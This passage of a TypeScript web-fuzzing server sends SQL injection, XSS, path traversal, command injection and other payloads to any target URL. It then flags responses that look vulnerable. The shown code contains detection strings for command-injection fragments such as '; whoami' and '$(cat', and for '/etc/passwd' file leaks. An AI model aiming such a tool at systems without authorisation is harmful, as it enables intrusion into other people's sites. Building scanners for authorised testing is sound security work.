    });
  } else if (response.time > 5000) {
    anomalies.push({
      type: 'slow-response',
      severity: 'medium',
      reason: `Moderate delay (${response.time}ms) - worth investigating`,
    });
  }

  // Size anomalies
  if (baseline) {
    const sizeRatio = response.contentLength / (baseline.contentLength || 1);
    
    if (response.contentLength > 1000000) {
      anomalies.push({
        type: 'large-response',
        severity: 'low',
        reason: `Very large response (${response.contentLength} bytes)`,
      });
    } else if (sizeRatio > 3 && response.contentLength > 1000) {
      anomalies.push({
        type: 'large-response',
        severity: 'medium',
        reason: `Response significantly larger than baseline (${Math.round(sizeRatio)}x)`,
      });
    } else if (sizeRatio < 0.3 && response.contentLength < 500 && response.status === 200) {
      anomalies.push({
        type: 'small-response',
        severity: 'low',
        reason: `Response significantly smaller than baseline (${Math.round(sizeRatio)}x)`,
      });
    }

    // Status change detection
    if (response.status !== baseline.statusCode) {
      anomalies.push({
        type: 'status-change',
        severity: 'medium',
        reason: `Status changed from ${baseline.statusCode} to ${response.status}`,
      });
    }
  }

  // Reflection detection (input appears in output)
  const escapedPayload = payload.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  if (escapedPayload.length > 2 && escapedPayload.length < 100) {
    try {
      const reflectionRegex = new RegExp(escapedPayload.replace(/[<>]/g, '.'), 'gi');
      if (reflectionRegex.test(response.body)) {
        anomalies.push({
          type: 'reflection',
          severity: getReflectionSeverity(payload),
          reason: 'Input reflected in response body',
          evidence: truncate(response.body.match(reflectionRegex)?.[0] || '', 100),
        });
      }
    } catch {
      // Skip invalid regex
    }
  }

  // Error message detection
  const errorPatterns = [
    /sql\s*syntax/i,
    /mysql/i,
    /postgresql/i,
    /oracle/i,
    /sqlite/i,
    /unclosed quotation mark/i,
    /unterminated string/i,
    /quoted string not properly terminated/i,
    /syntax error/i,
    /fatal error/i,
    /exception/i,
    /stack trace/i,
    /warning:\s*\w+/i,
    /parse error/i,
    /unexpected token/i,
  ];

  for (const pattern of errorPatterns) {
    if (pattern.test(response.body)) {
      anomalies.push({
        type: 'error-message',
        severity: 'high',
        reason: `Error message detected: ${pattern.source}`,
        evidence: truncate(response.body.match(pattern)?.[0] || '', 150),
      });
      break;
    }
  }

  // Specific vulnerability signatures
  checkVulnerabilitySignatures(response, payload, anomalies);

  return anomalies;
}

/**
 * Determine severity of reflected input based on payload type
 */
function getReflectionSeverity(payload: string): 'critical' | 'high' | 'medium' | 'low' | 'info' {
  const lowerPayload = payload.toLowerCase();
  
  // XSS payloads reflected are critical
  if (lowerPayload.includes('<script') || lowerPayload.includes('onerror') || lowerPayload.includes('onload')) {
    return 'critical';
  }
  if (lowerPayload.includes('<img') || lowerPayload.includes('<svg') || lowerPayload.includes('<iframe')) {
    return 'critical';
  }
  if (lowerPayload.includes('javascript:') || lowerPayload.includes('alert(')) {
    return 'critical';
  }
  
  // SQL injection reflected is high
  if (lowerPayload.includes("or '1'='1") || lowerPayload.includes("union select")) {
    return 'high';
  }
  if (lowerPayload.includes("' or ") || lowerPayload.includes("' --")) {
    return 'high';
  }
  
  // Path traversal reflected is high
  if (lowerPayload.includes('../etc/') || lowerPayload.includes('..\\..\\')) {
    return 'high';
  }
  
  // Command injection reflected is critical
  if (lowerPayload.includes('; cat ') || lowerPayload.includes('| cat ') || lowerPayload.includes('$(cat')) {
    return 'critical';
  }
  if (lowerPayload.includes('; whoami') || lowerPayload.includes('| whoami')) {
    return 'critical';
  }
  
  // General reflection is medium
  return 'medium';
}

/**
 * Check for specific vulnerability signatures in response
 */
function checkVulnerabilitySignatures(
  response: HttpResponse,
  payload: string,
  anomalies: AnomalyDetection[]
): void {
  const body = response.body.toLowerCase();
  const lowerPayload = payload.toLowerCase();

  // SQL Injection signatures
  if (lowerPayload.includes("'") || lowerPayload.includes('"')) {
    if (body.includes('sql syntax') || body.includes('mysql') || body.includes('sqlstate')) {
      if (!anomalies.some(a => a.reason.includes('SQL'))) {
        anomalies.push({
          type: 'error-message',
          severity: 'critical',
          reason: 'SQL error in response - possible SQL injection vulnerability!',
          evidence: truncate(body.match(/sql[^.]*/i)?.[0] || '', 150),
        });
      }
    }
  }

  // XSS signature - check if HTML tags are rendered (not escaped)
  if (lowerPayload.includes('<script') || lowerPayload.includes('<img')) {
    // If we see our tag without escaping, it's likely vulnerable
    if (body.includes('<script') || body.includes('onerror=')) {
      if (!anomalies.some(a => a.reason.includes('XSS'))) {
        anomalies.push({
          type: 'reflection',
          severity: 'critical',
          reason: 'Possible XSS - HTML tag injected without proper escaping!',
        });
      }
    }
  }

  // Path traversal signature
  if (lowerPayload.includes('/etc/passwd') || lowerPayload.includes('passwd')) {
    if (body.includes('root:') || body.includes('nobody:') || body.includes('daemon:')) {
      if (!anomalies.some(a => a.reason.includes('path traversal'))) {
        anomalies.push({
          type: 'error-message',
          severity: 'critical',
          reason: 'File contents leaked - Path traversal vulnerability confirmed!',
          evidence: truncate(body.substring(0, 200), 200),
        });
      }
    }
  }

  // Command injection signature
  if (lowerPayload.includes('whoami') || lowerPayload.includes('id') || lowerPayload.includes('uname')) {
    if ((body.includes('uid=') && body.includes('gid=')) || 
        body.includes('root') ||
        body.includes('linux') || body.includes('darwin')) {
      if (!anomalies.some(a => a.reason.includes('command'))) {
        anomalies.push({
          type: 'error-message',
          severity: 'critical',
          reason: 'Command output in response - Command injection vulnerability confirmed!',
          evidence: truncate(body.substring(0, 200), 200),
        });
      }
    }
  }

  // SSTI signature
  if (lowerPayload.includes('{{') || lowerPayload.includes('${') || lowerPayload.includes('{%')) {
    if (body.includes('49') || body.includes('7777777') || body.includes('module')) {
      if (!anomalies.some(a => a.reason.includes('template'))) {
        anomalies.push({
          type: 'error-message',
          severity: 'critical',
          reason: 'Template expression evaluated - SSTI vulnerability likely!',
          evidence: truncate(body.substring(0, 200), 200),
        });
      }
    }
  }
}

/**
 * Classify response based on detected anomalies
 */
function classifyResponse(anomalies: AnomalyDetection[]): {
  classification: ResponseClassification;
  isInteresting: boolean;
  interestReason: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
} {
  if (anomalies.length === 0) {
    return {
      classification: ResponseClassification.NORMAL,
      isInteresting: false,
      interestReason: '',
      severity: 'info',
    };
  }

  // Find highest severity anomaly
  const severities: Array<'critical' | 'high' | 'medium' | 'low' | 'info'> = ['critical', 'high', 'medium', 'low', 'info'];
  const maxSeverity = anomalies.reduce((max, curr) => {
    const maxIdx = severities.indexOf(max.severity);
    const currIdx = severities.indexOf(curr.severity);
    return currIdx > maxIdx ? curr : max;
  }, anomalies[0]);

  const hasCriticalOrHigh = anomalies.some(a => 
    a.severity === 'critical' || a.severity === 'high'
  );

  if (hasCriticalOrHigh) {
    return {
      classification: ResponseClassification.VULNERABLE,
      isInteresting: true,
      interestReason: anomalies.map(a => a.reason).join('; '),
      severity: maxSeverity.severity,
    };
  }

  if (anomalies.some(a => a.severity === 'medium')) {
    return {
      classification: ResponseClassification.SUSPICIOUS,
      isInteresting: true,
      interestReason: anomalies.map(a => a.reason).join('; '),
      severity: 'medium',
    };
  }

  return {
    classification: ResponseClassification.INTERESTING,
    isInteresting: true,
    interestReason: anomalies.map(a => a.reason).join('; '),
    severity: 'low',
  };
}

// ============================================================================
// Main Fuzzing Execution
// ============================================================================

/**
 * Execute a single fuzz request with the given payload
 */
async function executeFuzzRequest(
  config: FuzzConfig,
  payload: string,
  mutationType: MutationType,
  baseline: BaselineData | null
): Promise<FuzzResult> {
  const id = generateId();
  const timestamp = new Date();
  const method = config.method || 'GET';

  // Build the request URL/body based on configuration
  const { url, body, headers } = buildUrlWithPayload(
    config.targetUrl,
    method,
    config.position,
    payload,
    config.contentType
  );

  try {
    const response = await makeRealRequest(url, method, {
      headers: { ...config.headers, ...headers },
      body: body,
      timeout: config.timeout || 15000,
      followRedirects: config.followRedirects || false,
    });

    // Detect anomalies
    const anomalies = detectAnomalies(response, baseline, payload);
    
    // Classify response
    const { classification, isInteresting, interestReason, severity } = classifyResponse(anomalies);

    // Get redirect URL if present
    const redirectUrl = response.redirectedUrl || response.headers['location'] || null;

    // Extract most significant anomaly
    const primaryAnomaly = anomalies.length > 0 ? anomalies[0].type : undefined;
    const primaryEvidence = anomalies.find(a => a.evidence)?.evidence;

    // Apply filters
    const matchedFilters: string[] = [];
    
    if (config.filterStatusCodes && !config.filterStatusCodes.includes(response.status)) {
      matchedFilters.push(`status:${response.status}`);
    }
    if (config.excludeStatusCodes?.includes(response.status)) {
      matchedFilters.push(`exclude_status:${response.status}`);
    }
    if (config.filterSize) {
      if (config.filterSize.min && response.contentLength < config.filterSize.min) {
        matchedFilters.push(`size_min`);
      }
      if (config.filterSize.max && response.contentLength > config.filterSize.max) {
        matchedFilters.push(`size_max`);
      }
    }
    if (config.filterResponseTime) {
      if (config.filterResponseTime.min && response.time < config.filterResponseTime.min) {
        matchedFilters.push(`time_min`);
      }
      if (config.filterResponseTime.max && response.time > config.filterResponseTime.max) {
        matchedFilters.push(`time_max`);
      }
    }

    return {
      id,
      payload,
      payloadType: mutationType,
      url,
      method,
      statusCode: response.status,
      statusText: response.statusText,
      classification,
      contentLength: response.contentLength,
      words: countWords(response.body),
      lines: countLines(response.body),
      responseTime: response.time,
      contentType: response.headers['content-type'] || null,
      headers: response.headers,
      redirectUrl,
      bodyPreview: config.showBodyPreview ? truncate(response.body, config.bodyPreviewLength || 300) : '',
      timestamp,
      matchedFilters,
      isInteresting: isInteresting && matchedFilters.length === 0,
      interestReason: isInteresting ? interestReason : undefined,
      anomaly: primaryAnomaly,
      evidence: primaryEvidence,
      severity: isInteresting ? severity : undefined,
    };
  } catch (error) {
    const err = error as Error;
    return {
      id,
      payload,
      payloadType: mutationType,
      url,
      method,
      statusCode: 0,
      statusText: 'Error',
      classification: ResponseClassification.ERROR,
      contentLength: 0,
      words: 0,
      lines: 0,
      responseTime: 0,
      contentType: null,
      headers: {},
      redirectUrl: null,
      bodyPreview: '',
      timestamp,
      matchedFilters: [],
      isInteresting: true,  // Errors can be interesting
      interestReason: `Connection error: ${err.message}`,
      anomaly: 'connection-error',
      severity: 'low',
    };
  }
}

/**
 * Get baseline response for comparison
 */
async function getBaseline(config: FuzzConfig): Promise<BaselineData> {
  const baselinePayload = config.baselinePayload || 'BASELINE_TEST_12345';
  const method = config.method || 'GET';
  
  const { url, body, headers } = buildUrlWithPayload(
    config.targetUrl,
    method,
    config.position,
    baselinePayload,
    config.contentType
  );

  try {
    const response = await makeRealRequest(url, method, {
      headers: { ...config.headers, ...headers },
      body: body,
      timeout: config.timeout || 15000,
      followRedirects: config.followRedirects || false,
    });

    return {
      statusCode: response.status,
      contentLength: response.contentLength,
      words: countWords(response.body),
      lines: countLines(response.body),
      responseTime: response.time,
    };
  } catch {
    // Return default baseline if request fails
    return {
      statusCode: 200,
      contentLength: 0,
      words: 0,
      lines: 0,
      responseTime: 0,
    };
  }
}

/**
 * Generate all payloads based on mutation types
 */
function generateAllPayloads(mutations: MutationType[], customPayloads?: string[]): Array<{ payload: string; type: MutationType }> {
  const allPayloads: Array<{ payload: string; type: MutationType }> = [];

  // Add custom payloads first
  if (customPayloads && customPayloads.length > 0) {
    for (const p of customPayloads) {
      allPayloads.push({ payload: p, type: MutationType.SQL_INJECTION });  // Default type for custom
    }
  }

  // Add payloads from selected mutation types
  for (const mutation of mutations) {
    const payloads = PAYLOAD_REGISTRY[mutation];
    if (payloads) {
      for (const p of payloads) {
        allPayloads.push({ payload: p, type: mutation });
      }
    }
  }

  return allPayloads;
}

/**
 * Execute complete fuzzing session
 */
async function executeFuzzSession(config: FuzzConfig): Promise<FuzzSession> {
  const sessionId = config.sessionId || generateId();
  const startTime = new Date();
  
  console.log(`[${getTimestamp()}] Starting fuzz session: ${sessionId}`);
  console.log(`[${getTimestamp()}] Target: ${config.targetUrl}`);

  // Get baseline for comparison
  console.log(`[${getTimestamp()}] Establishing baseline...`);
  const baseline = await getBaseline(config);
  console.log(`[${getTimestamp()}] Baseline established: ${JSON.stringify(baseline)}`);

  // Generate payloads
  const mutations = config.mutations || [MutationType.ALL];
  const allPayloads = generateAllPayloads(mutations, config.customPayloads);
  console.log(`[${getTimestamp()}] Generated ${allPayloads.length} payloads`);

  const results: FuzzResult[] = [];
  const errors: string[] = [];
  const concurrency = config.concurrency || 5;

  // Process payloads in batches
  for (let i = 0; i < allPayloads.length; i += concurrency) {
    const batch = allPayloads.slice(i, i + concurrency);
    
    // Add delay between batches if configured
    if (i > 0 && config.delay) {
      await new Promise(resolve => setTimeout(resolve, config.delay));
    }

    const batchResults = await Promise.allSettled(
      batch.map(({ payload, type }) => executeFuzzRequest(config, payload, type, baseline))
    );

    for (const result of batchResults) {
      if (result.status === 'fulfilled') {
        results.push(result.value);
        
        // Log interesting findings immediately
        if (result.value.isInteresting) {
          console.log(`[${getTimestamp()}] [!] INTERESTING: ${result.value.payload.substring(0, 50)} -> ${result.value.statusCode} (${result.value.severity}) - ${result.value.interestReason}`);
        }
      } else {
        errors.push(result.reason?.message || 'Unknown error');
      }
    }

    // Progress logging every 50 requests
    if ((i + concurrency) % 50 < concurrency && i + concurrency < allPayloads.length) {
      console.log(`[${getTimestamp()}] Progress: ${Math.min(i + concurrency, allPayloads.length)}/${allPayloads.length} requests completed`);
    }
  }

  const endTime = new Date();
  const duration = endTime.getTime() - startTime.getTime();

  // Calculate statistics
  const successfulRequests = results.filter(r => r.statusCode > 0);
  const statistics: SessionStatistics = {
    totalRequests: results.length,
    successfulRequests: successfulRequests.length,
    failedRequests: results.length - successfulRequests.length,
    averageResponseTime: successfulRequests.length > 0 
      ? Math.round(successfulRequests.reduce((sum, r) => sum + r.responseTime, 0) / successfulRequests.length)
      : 0,
    minResponseTime: successfulRequests.length > 0
      ? Math.min(...successfulRequests.map(r => r.responseTime))
      : 0,
    maxResponseTime: successfulRequests.length > 0
      ? Math.max(...successfulRequests.map(r => r.responseTime))
      : 0,
    averageContentLength: successfulRequests.length > 0
      ? Math.round(successfulRequests.reduce((sum, r) => sum + r.contentLength, 0) / successfulRequests.length)
      : 0,
    byStatusCode: {} as Record<number, number>,
    byClassification: {} as Record<ResponseClassification, number>,
    interestingCount: results.filter(r => r.isInteresting).length,
    suspiciousCount: results.filter(r => r.classification === ResponseClassification.SUSPICIOUS).length,
    vulnerableCount: results.filter(r => r.classification === ResponseClassification.VULNERABLE).length,
    duration,
    requestsPerSecond: duration > 0 ? Math.round(results.length / (duration / 1000) * 10) / 10 : 0,
  };

  // Count by status code
  for (const result of results) {
    statistics.byStatusCode[result.statusCode] = (statistics.byStatusCode[result.statusCode] || 0) + 1;
    statistics.byClassification[result.classification] = (statistics.byClassification[result.classification] || 0) + 1;
  }

  console.log(`[${getTimestamp()}] Fuzz session complete: ${results.length} requests in ${duration}ms`);

  return {
    id: sessionId,
    config,
    status: 'completed',
    startTime,
    endTime,
    totalPayloads: allPayloads.length,
    completedPayloads: results.length,
    results,
    errors,
    statistics,
  };
}

// ============================================================================
// HTTP Server API
// ============================================================================

const PORT = 3031;

// Active sessions storage
const activeSessions = new Map<string, FuzzSession>();
let totalSessions = 0;
let totalRequests = 0;
const serverStartTime = Date.now();

const server = serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;

    // CORS headers
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
      'Content-Type': 'application/json',
    };

    // Handle preflight
    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    try {
      // Health check
      if (path === '/health') {
        return Response.json({
          status: 'ok',
          service: 'fuzzer',
          version: '2.0.0',
          uptime: Date.now() - serverStartTime,
          activeSessions: activeSessions.size,
          timestamp: getTimestamp(),
        }, { headers: corsHeaders });
      }

      // Root endpoint - service info
      if (path === '/' && req.method === 'GET') {
        return Response.json({
          service: 'Fuzzing Engine v2.0 - PRODUCTION READY',
          description: 'Professional web application fuzzer with real HTTP request capabilities',
          port: PORT,
          endpoints: {
            'POST /fuzz': 'Execute a fuzzing session',
            'POST /quick-fuzz': 'Quick fuzz with defaults',
            'GET /mutations': 'List available mutation types',
            'GET /mutations/:type': 'Get payloads for specific mutation type',
            'GET /sessions': 'List active/completed sessions',
            'GET /sessions/:id': 'Get session details',
            'DELETE /sessions/:id': 'Stop/delete session',
            'GET /health': 'Health check',
            'GET /stats': 'Dashboard statistics',
          },
          mutationTypes: Object.values(MutationType),
          features: [
            'REAL HTTP requests to target URLs',
            'Multiple mutation types (SQLi, XSS, LFI, RCE, etc.)',
            'Anomaly detection based on response analysis',
            'Baseline comparison for accurate detection',
            'Concurrent request handling',
            'Response classification (Normal/Interesting/Suspicious/Vulnerable)',
            'Vulnerability signature matching',
            'Time-based blind injection detection',
            'Input reflection detection',
            'Custom payload support',
          ],
        }, { headers: corsHeaders });
      }

      // List available mutation types and their payload counts
      if (path === '/mutations' && req.method === 'GET') {
        const mutationInfo = Object.entries(PAYLOAD_REGISTRY).map(([type, payloads]) => ({
          type,
          name: type.replace(/-/g, ' ').replace(/\b\w/g, l => l.toUpperCase()),
          payloadCount: payloads.length,
          description: getMutationDescription(type as MutationType),
        }));

        return Response.json({
          totalMutations: Object.keys(PAYLOAD_REGISTRY).length,
          totalPayloads: Object.values(PAYLOAD_REGISTRY).reduce((sum, p) => sum + p.length, 0),
          mutations: mutationInfo,
        }, { headers: corsHeaders });
      }

      // Get payloads for specific mutation type
      if (path.startsWith('/mutations/') && req.method === 'GET') {
        const mutationType = path.split('/')[2] as MutationType;
        
        if (!PAYLOAD_REGISTRY[mutationType]) {
          return Response.json({
            error: 'Unknown mutation type',
            availableTypes: Object.keys(PAYLOAD_REGISTRY),
          }, { status: 404, headers: corsHeaders });
        }

        const showPayloads = url.searchParams.get('showPayloads') === 'true';
        
        return Response.json({
          type: mutationType,
          description: getMutationDescription(mutationType),
          payloadCount: PAYLOAD_REGISTRY[mutationType].length,
          payloads: showPayloads ? PAYLOAD_REGISTRY[mutationType] : undefined,
          samplePayloads: PAYLOAD_REGISTRY[mutationType].slice(0, 10),
        }, { headers: corsHeaders });
      }

      // Execute full fuzzing session
      if (path === '/fuzz' && req.method === 'POST') {
        const body = await req.json() as Partial<FuzzConfig>;
        
        if (!body.targetUrl) {
          return Response.json({
            error: 'Missing required parameter: targetUrl',
            example: {
              targetUrl: 'https://example.com/search',
              position: 'q',
              mutations: ['sql-injection', 'xss'],
              method: 'GET',
            }
          }, { status: 400, headers: corsHeaders });
        }

        // Validate URL
        try {
          new URL(body.targetUrl);
        } catch {
          return Response.json({ error: 'Invalid URL format' }, { status: 400, headers: corsHeaders });
        }

        const config: FuzzConfig = {
          sessionId: body.sessionId,
          targetUrl: body.targetUrl,
          method: body.method || 'GET',
          mutations: body.mutations || [MutationType.ALL],
          customPayloads: body.customPayloads,
          position: body.position,
          headers: body.headers,
          body: body.body,
          contentType: body.contentType,
          baselinePayload: body.baselinePayload,
          filterStatusCodes: body.filterStatusCodes,
          excludeStatusCodes: body.excludeStatusCodes,
          filterSize: body.filterSize,
          filterWords: body.filterWords,
          filterLines: body.filterLines,
          filterResponseTime: body.filterResponseTime,
          concurrency: body.concurrency || 5,
          timeout: body.timeout || 15000,
          delay: body.delay,
          followRedirects: body.followRedirects || false,
          showBodyPreview: body.showBodyPreview || false,
          bodyPreviewLength: body.bodyPreviewLength || 300,
          autoClassify: body.autoClassify ?? true,
        };

        // Run fuzzing asynchronously (don't await for immediate response)
        const sessionPromise = executeFuzzSession(config);
        
        // Store session
        const tempSession: FuzzSession = {
          id: config.sessionId || '',
          config,
          status: 'running',
          startTime: new Date(),
          totalPayloads: 0,
          completedPayloads: 0,
          results: [],
          errors: [],
          statistics: {
            totalRequests: 0,
            successfulRequests: 0,
            failedRequests: 0,
            averageResponseTime: 0,
            minResponseTime: 0,
            maxResponseTime: 0,
            averageContentLength: 0,
            byStatusCode: {},
            byClassification: {},
            interestingCount: 0,
            suspiciousCount: 0,
            vulnerableCount: 0,
            duration: 0,
            requestsPerSecond: 0,
          },
        };
        activeSessions.set(tempSession.id || 'pending', tempSession);

        // Wait for completion
        const session = await sessionPromise;
        activeSessions.set(session.id, session);
        totalSessions++;
        totalRequests += session.results.length;

        // Return only interesting results by default (to reduce response size)
        const returnAllResults = url.searchParams.get('all') === 'true';
        const interestingResults = session.results.filter(r => r.isInteresting);

        return Response.json({
          ...session,
          results: returnAllResults ? session.results : interestingResults,
          interestingOnly: !returnAllResults,
          totalResults: session.results.length,
          returnedResults: returnAllResults ? session.results.length : interestingResults.length,
        }, { headers: corsHeaders });
      }

      // Quick fuzz endpoint (simplified, uses defaults)
      if (path === '/quick-fuzz' && req.method === 'POST') {
        const body = await req.json() as { targetUrl: string; mutations?: MutationType[] };
        
        if (!body.targetUrl) {
          return Response.json({ error: 'Missing targetUrl' }, { status: 400, headers: corsHeaders });
        }

        const session = await executeFuzzSession({
          targetUrl: body.targetUrl,
          mutations: body.mutations || [MutationType.SQL_INJECTION, MutationType.XSS, MutationType.PATH_TRAVERSAL],
          concurrency: 3,
          timeout: 10000,
        });

        activeSessions.set(session.id, session);
        totalSessions++;

        return Response.json({
          sessionId: session.id,
          interestingFindings: session.results.filter(r => r.isInteresting),
          summary: session.statistics,
        }, { headers: corsHeaders });
      }

      // List sessions
      if (path === '/sessions' && req.method === 'GET') {
        const sessions = Array.from(activeSessions.values()).map(s => ({
          id: s.id,
          targetUrl: s.config.targetUrl,
          status: s.status,
          totalPayloads: s.totalPayloads,
          interestingCount: s.statistics.interestingCount,
          vulnerableCount: s.statistics.vulnerableCount,
          duration: s.statistics.duration,
          startTime: s.startTime,
        }));

        return Response.json({
          totalSessions: sessions.length,
          sessions: sessions.sort((a, b) => b.startTime.getTime() - a.startTime.getTime()),
        }, { headers: corsHeaders });
      }

      // Get specific session
      if (path.startsWith('/sessions/') && req.method === 'GET') {
        const sessionId = path.split('/')[2];
        const session = activeSessions.get(sessionId);

        if (!session) {
          return Response.json({ error: 'Session not found' }, { status: 404, headers: corsHeaders });
        }

        const returnAll = url.searchParams.get('all') === 'true';
        return Response.json({
          ...session,
          results: returnAll ? session.results : session.results.filter(r => r.isInteresting),
        }, { headers: corsHeaders });
      }

      // Delete session
      if (path.startsWith('/sessions/') && req.method === 'DELETE') {
        const sessionId = path.split('/')[2];
        const deleted = activeSessions.delete(sessionId);

        if (!deleted) {
          return Response.json({ error: 'Session not found' }, { status: 404, headers: corsHeaders });
        }

        return Response.json({ success: true, message: 'Session deleted' }, { headers: corsHeaders });
      }

      // Dashboard stats
      if (path === '/stats' && req.method === 'GET') {
        const allSessions = Array.from(activeSessions.values());
        const stats: DashboardStats = {
          activeSessions: allSessions.filter(s => s.status === 'running').length,
          totalSessions: totalSessions,
          totalRequests: totalRequests,
          totalFindings: allSessions.reduce((sum, s) => sum + s.statistics.interestingCount, 0),
          averageRps: totalRequests > 0 
            ? Math.round(totalRequests / ((Date.now() - serverStartTime) / 1000) * 10) / 10 
            : 0,
          uptime: Date.now() - serverStartTime,
        };

        return Response.json(stats, { headers: corsHeaders });
      }

      // 404
      return Response.json({
        error: 'Not Found',
        endpoints: ['/', '/health', '/fuzz', '/quick-fuzz', '/mutations', '/sessions', '/stats'],
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Server error:', error);
      return Response.json({
        error: 'Internal Server Error',
        message: error instanceof Error ? error.message : 'Unknown error',
      }, { status: 500, headers: corsHeaders });
    }
  },
});

/**
 * Get human-readable description for mutation type
 */
function getMutationDescription(type: MutationType): string {
  const descriptions: Record<MutationType, string> = {
    [MutationType.SQL_INJECTION]: 'SQL Injection - Tests for database injection vulnerabilities using various SQL payloads',
    [MutationType.XSS]: 'Cross-Site Scripting - Tests for JavaScript injection using various XSS vectors',
    [MutationType.PATH_TRAVERSAL]: 'Path Traversal/LFI - Tests for local file inclusion using directory traversal',
    [MutationType.COMMAND_INJECTION]: 'Command Injection - Tests for OS command execution vulnerabilities',
    [MutationType.SPECIAL_CHARS]: 'Special Characters - Tests input handling with unusual characters',
    [MutationType.FORMAT_STRING]: 'Format String - Tests for format string vulnerabilities',
    [MutationType.NULL_BYTES]: 'Null Bytes - Tests for null byte truncation/bypass issues',
    [MutationType.BUFFER_OVERFLOW]: 'Buffer Overflow - Tests for size limit handling issues',
    [MutationType.SSTI]: 'Server-Side Template Injection - Tests for template engine injection',
    [MutationType.SSRF]: 'Server-Side Request Forgery - Tests for internal network access',
    [MutationType.OPEN_REDIRECT]: 'Open Redirect - Tests for URL redirection abuse',
    [MutationType.LDAP_INJECTION]: 'LDAP Injection - Tests for LDAP query manipulation',
    [MutationType.XXE]: 'XML External Entity - Tests for XML parser vulnerabilities',
    [MutationType.ALL]: 'All Mutations - Comprehensive testing with all payload types',
  };
  return descriptions[type] || 'Unknown mutation type';
}

console.log(`
╔══════════════════════════════════════════════════════════════════╗
║          FUZZING ENGINE v2.0 - PRODUCTION READY                ║
╠══════════════════════════════════════════════════════════════════╣
║  ✓ Real HTTP requests to target URLs                            ║
║  ✓ Multiple mutation types (SQLi, XSS, LFI, RCE, SSTI...)      ║
║  ✓ Anomaly detection & response classification                 ║
║  ✓ Vulnerability signature matching                             ║
║  ✓ Time-based blind injection detection                         ║
║  ✓ Input reflection detection                                   ║
║  ✓ Baseline comparison for accuracy                             ║
╠══════════════════════════════════════════════════════════════════╣
║  Available Mutations:                                           ║
║  • sql-injection (${SQL_INJECTION_PAYLOADS.length} payloads)                    ║
║  • xss (${XSS_PAYLOADS.length} payloads)                                  ║
║  • path-traversal (${PATH_TRAVERSAL_PAYLOADS.length} payloads)                        ║
║  • command-injection (${COMMAND_INJECTION_PAYLOADS.length} payloads)                   ║
║  • ssti (${SSTI_PAYLOADS.length} payloads)                                 ║
║  • ssrf (${SSRF_PAYLOADS.length} payloads)                                 ║
║  • And more...                                                   ║
╠══════════════════════════════════════════════════════════════════╣
║  Server running on port: ${PORT}                                  ║
╚══════════════════════════════════════════════════════════════════╝
`);

export { server };
export default server;
